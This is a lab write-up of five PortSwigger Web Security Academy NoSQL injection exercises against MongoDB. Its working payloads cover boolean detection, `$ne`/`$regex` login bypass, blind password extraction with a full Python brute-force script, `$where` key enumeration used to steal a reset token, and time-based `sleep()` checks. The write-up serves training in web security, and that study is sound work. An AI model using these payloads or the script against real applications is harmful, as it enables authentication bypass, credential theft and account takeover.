# NoSQL Injection - PortSwigger Web Security Academy

![NoSQL Injection](images/overview/nosql-injection.png)

﷽

## Concept

NoSQL injection manipulates query structure (not string escape) using operators: `$ne`, `$regex`, `$where`, `$gt`, `$lt`, boolean `&&`/`||`. Unlike SQLi, breaks query "mold" with operator objects. Impact: auth bypass, data extraction, RCE via `$where`. Prevention: typed/parameterized queries, reject operator objects, schema validation, avoid string-built queries.

---

<details>
<summary>1. Detecting NoSQL injection</summary>

**Screenshots:**

![Lab open](images/01-detecting-nosql-injection/01-open.png)
![Shop Gifts category filter](images/01-detecting-nosql-injection/02-open-gift-parameter.png)
![Burp send filter request to Repeater](images/01-detecting-nosql-injection/03-send-to-repeater.png)
![Repeater test single quote](images/01-detecting-nosql-injection/04-test-single-quote.png)
![Repeater test plus comment](images/01-detecting-nosql-injection/05-test-plus-comment.png)
![Repeater URL encode plus](images/01-detecting-nosql-injection/06-url-encode-plus.png)
![Repeater false boolean condition](images/01-detecting-nosql-injection/07-false-boolean-condition.png)
![Repeater URL encode payload](images/01-detecting-nosql-injection/08-url-encode-payload.png)
![Repeater true boolean condition](images/01-detecting-nosql-injection/09-true-boolean-condition.png)
![Repeater always true payload](images/01-detecting-nosql-injection/10-always-true-payload.png)
![Burp open response in browser](images/01-detecting-nosql-injection/11-open-response-in-browser.png)
![Burp copy response URL to browser](images/01-detecting-nosql-injection/12-copy-response-url.png)
![All products displayed](images/01-detecting-nosql-injection/13-completed.png)

Endpoint: `GET /filter?category=Gifts` (MongoDB).

**Payloads:**

```http
# Single quote → JS syntax error
GET /filter?category=Gifts' HTTP/2
# Error: "SyntaxError: unterminated string literal"

# '+' comment → error, URL-encode + as %2b
GET /filter?category=Gifts'%2b' HTTP/2
# 200 OK, normal response

# Boolean false condition
GET /filter?category=Gifts'&&0&&'x HTTP/2
# No products returned

# Boolean true condition
GET /filter?category=Gifts'&&1&&'x HTTP/2
# Products returned

# Always-true override
GET /filter?category=Gifts'||1||' HTTP/2
# All products (including unreleased) displayed
```

Root cause: Category parameter concatenated into MongoDB query string without sanitization; JS interpreter executes injected boolean logic.

</details>

---

<details>
<summary>2. Exploiting NoSQL operator injection to bypass authentication</summary>

**Screenshots:**

![Lab open](images/02-exploiting-nosql-operator-injection-bypass-authentication/01-open.png)
![My Account logged in as wiener](images/02-exploiting-nosql-operator-injection-bypass-authentication/02-login-as-wiener.png)
![Burp send login request to Repeater](images/02-exploiting-nosql-operator-injection-bypass-authentication/03-send-login-to-repeater.png)
![Repeater login response Location shows wiener](images/02-exploiting-nosql-operator-injection-bypass-authentication/04-response-location-wiener.png)
![Repeater $regex w + $ne matches wiener](images/02-exploiting-nosql-operator-injection-bypass-authentication/05-regex-w-ne-returns-wiener.png)
![Repeater $regex a returns unexpected records](images/02-exploiting-nosql-operator-injection-bypass-authentication/06-regex-a-unexpected-records.png)
![Repeater $regex ad returns administrator](images/02-exploiting-nosql-operator-injection-bypass-authentication/07-regex-ad-returns-admin.png)
![Repeater redirect response for admin session](images/02-exploiting-nosql-operator-injection-bypass-authentication/08-response-redirect-admin.png)
![Burp show response in browser](images/02-exploiting-nosql-operator-injection-bypass-authentication/09-open-response-in-browser.png)
![Logged in as administrator](images/02-exploiting-nosql-operator-injection-bypass-authentication/10-completed-admin-login.png)

Endpoint: `POST /login` (JSON body).

**Payloads:**

```http
# Normal login
POST /login HTTP/2
Content-Type: application/json
{"username":"wiener","password":"peter"}
# 302 Found, Location: /my-account?id=wiener

# $ne (not equal) + $regex bypass
POST /login HTTP/2
Content-Type: application/json
{"username":{"$regex":"w"},"password":{"$ne":""}}
# 302 Found, Location: /my-account?id=wiener

# $regex 'a' → unexpected records (multiple matches)
{"username":{"$regex":"a"},"password":{"$ne":""}}
# Error: "Query returned unexpected number of records"

# $regex 'ad' → administrator
POST /login HTTP/2
Content-Type: application/json
{"username":{"$regex":"ad"},"password":{"$ne":""}}
# 302 Found, Location: /my-account?id=adminobtmgyqt
# Session cookie for administrator
```

Root cause: JSON parser allows operator objects (`$regex`, `$ne`) in username/password fields, manipulating query logic.

</details>

---

<details>
<summary>3. Exploiting NoSQL injection to extract data</summary>

**Screenshots:**

![Lab open](images/03-exploiting-nosql-injection-extract-data/01-open.png)
![My Account logged in as wiener](images/03-exploiting-nosql-injection-extract-data/02-login-wiener-my-account.png)
![Burp user lookup request for wiener](images/03-exploiting-nosql-injection-extract-data/03-user-lookup-wiener-request.png)
![Repeater lookup administrator returns user details](images/03-exploiting-nosql-injection-extract-data/04-lookup-administrator-response.png)
![Repeater single quote causes error](images/03-exploiting-nosql-injection-extract-data/05-single-quote-error.png)
![Repeater URL-encoded plus restores valid response](images/03-exploiting-nosql-injection-extract-data/06-url-encoded-plus-bypass.png)
![Repeater false boolean condition returns no user](images/03-exploiting-nosql-injection-extract-data/07-false-boolean-condition.png)
![Repeater true boolean condition returns administrator](images/03-exploiting-nosql-injection-extract-data/08-true-boolean-condition.png)
![Repeater test password length > 1](images/03-exploiting-nosql-injection-extract-data/09-password-length-greater-than-1.png)
![Intruder Sniper setup for password length](images/03-exploiting-nosql-injection-extract-data/10-intruder-password-length-setup.png)
![Intruder password length results](images/03-exploiting-nosql-injection-extract-data/11-intruder-password-length-results.png)
![Intruder password length match response](images/03-exploiting-nosql-injection-extract-data/12-password-length-match-response.png)
![Intruder password length no-match response](images/03-exploiting-nosql-injection-extract-data/13-password-length-no-match-response.png)
![Repeater test password character at index 0](images/03-exploiting-nosql-injection-extract-data/14-test-password-char-index-0.png)
![Intruder Cluster bomb positions](images/03-exploiting-nosql-injection-extract-data/15-cluster-bomb-positions.png)
![Intruder Cluster bomb charset payload](images/03-exploiting-nosql-injection-extract-data/16-cluster-bomb-charset-payload.png)
![Intruder select Cluster bomb attack](images/03-exploiting-nosql-injection-extract-data/17-select-cluster-bomb-attack.png)
![Python extraction script part 1](images/03-exploiting-nosql-injection-extract-data/18-python-extraction-script.png)
![Python extraction script part 2](images/03-exploiting-nosql-injection-extract-data/19-python-extraction-script-part-2.png)
![Python script output extracts password](images/03-exploiting-nosql-injection-extract-data/20-python-script-output-password.png)
![Intruder character extraction results](images/03-exploiting-nosql-injection-extract-data/21-intruder-char-extraction-results.png)
![Login as administrator](images/03-exploiting-nosql-injection-extract-data/22-login-as-administrator.png)
![Logged in as administrator](images/03-exploiting-nosql-injection-extract-data/23-completed-administrator.png)

Endpoint: `GET /user/lookup?user=...` (boolean-based blind).

**Payloads:**

```http
# Normal lookup
GET /user/lookup?user=administrator HTTP/2
# {"username":"administrator","email":"admin@normal-user.net","role":"administrator"}

# Single quote → error
GET /user/lookup?user=administrator' HTTP/2
# JS SyntaxError

# URL-encode + bypass
GET /user/lookup?user=administrator'%2b' HTTP/2
# 200 OK

# Boolean false (password.length > 1)
GET /user/lookup?user=administrator'+%26%26+this.password.length>1+||+'a'=='b HTTP/2
# {"message":"Could not find user"}

# Boolean true
GET /user/lookup?user=administrator'+%26%26+'2!sad%ad'2 HTTP/2
# Returns administrator details

# Password length (Intruder Sniper, numeric)
GET /user/lookup?user=administrator'+%26%26+this.password.length>8+||+'a'=='b HTTP/2
# Match response: 209 bytes (admin details) / No-match: 151 bytes ("Could not find user")

# Character extraction (Cluster bomb: index 0-7 × charset a-z,0-9)
GET /user/lookup?user=administrator'+%26%26+this.password[0]=='w'+||+'a'=='b HTTP/2
```

**Python automation:**

```python
import requests, string, urllib.parse

URL = "https://<target>.web-security-academy.net/user/lookup"
COOKIES = {"session": "<session>"}
HEADERS = {"User-Agent": "Mozilla/5.0"}
CHARSET = string.ascii_lowercase + string.digits

def check(payload):
    r = requests.get(URL, params={"user": payload}, cookies=COOKIES, headers=HEADERS)
    return "administrator" in r.text

# Length
for length in range(1, 65):
    payload = f"administrator' && this.password.length == {length} || 'a'=='b"
    if check(payload):
        print(f"[+] Password length: {length}")
        break

# Characters
password = ""
for index in range(length):
    for char in CHARSET:
        payload = f"administrator' && this.password[{index}] == '{char}' || 'a'=='b"
        if check(payload):
            password += char
            print(f"[+] {index}: {char} | {password}")
            break

print(f"[+] Password: {password}")
# Result: wlnpqphm
```

Root cause: Boolean-based blind NoSQLi via `$where`/`this` object in lookup parameter; response content differs on condition.

</details>

---

<details>
<summary>4. Exploiting NoSQL operator injection to extract unknown fields</summary>

**Screenshots:**

![Lab open](images/04-exploiting-nosql-operator-injection-unknown-fields/01-open.png)
![Burp send carlos login to Repeater](images/04-exploiting-nosql-operator-injection-unknown-fields/02-send-login-carlos-repeater.png)
![Repeater $where false → invalid credentials](images/04-exploiting-nosql-operator-injection-unknown-fields/03-where-false-invalid-credentials.png)
![Repeater $where true → account locked](images/04-exploiting-nosql-operator-injection-unknown-fields/04-where-true-account-locked.png)
![Forgot password submit carlos](images/04-exploiting-nosql-operator-injection-unknown-fields/05-forgot-password-carlos.png)
![Password reset email confirmation](images/04-exploiting-nosql-operator-injection-unknown-fields/06-reset-email-confirmation.png)
![Python enumerate keys, extract changePwd token](images/04-exploiting-nosql-operator-injection-unknown-fields/07-enumerate-keys-extract-changepwd-token.png)
![Burp use changePwd token in forgot-password](images/04-exploiting-nosql-operator-injection-unknown-fields/08-use-changepwd-token-forgot-password.png)
![Set new password carlos](images/04-exploiting-nosql-operator-injection-unknown-fields/09-set-new-password-carlos.png)
![Login carlos with new password](images/04-exploiting-nosql-operator-injection-unknown-fields/10-login-carlos-new-password.png)
![Logged in as carlos](images/04-exploiting-nosql-operator-injection-unknown-fields/11-completed-carlos.png)

Endpoint: `POST /login` (JSON). `$where` with JavaScript.

**Payloads:**

```http
# $where false → invalid credentials
POST /login HTTP/2
Content-Type: application/json
{"username":"carlos","password":{"$ne":"test"},"$where":"0"}
# "Invalid username or password"

# $where true → account locked
{"username":"carlos","password":{"$ne":"test"},"$where":"1"}
# "Account locked: please reset your password"

# Enumerate object keys via $where regex
# Python script:
for idx in range(6):
    for pos in range(30):
        for ch in CHARSET:
            payload = {
                "username": "carlos",
                "password": {"$ne": "test"},
                "$where": f"Object.keys(this)[{idx}].match('^.{{{pos}}}{re.escape(ch)}.*')"
            }
            if is_true(post(payload)):
                name += ch
                break

# Keys found:
# _id, username, password, email, changePwd, aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa

# Extract changePwd token (length + value)
payload = {"$where": f"this.changePwd.match('^.{{{i}}}$')"}
payload = {"$where": f"this.changePwd.match('^.{{{pos}}}{re.escape(ch)}.*')"}

# Token: c878182cO4b6387F (16 chars)

# Use token in forgot-password
GET /forgot-password?changePwd=c878182c04b6387f HTTP/2
# Set new password, login as carlos
```

Root cause: `$where` allows arbitrary JavaScript; `Object.keys(this)` enumerates document fields; regex match extracts values.

</details>

---

<details>
<summary>5. NoSQL injection - time-based</summary>

**Screenshots:**

![Time-based test wait response sleep 5000](images/05-time-based/01-wait-response-sleep-5000.png)
![Response delay 5184ms](images/05-time-based/02-response-delay-5184ms.png)

Endpoint: `POST /login` (JSON). Blind → time-based via `sleep()`.

**Payload:**

```http
POST /login HTTP/2
Content-Type: application/json
{
  "username": "carlos",
  "password": {"$ne": "test"},
  "$where": "sleep(5000)"
}
```

Response delay ~5184ms confirms blind injection.

Root cause: `$where` executes JavaScript; `sleep(5000)` creates measurable delay for boolean oracle.

</details>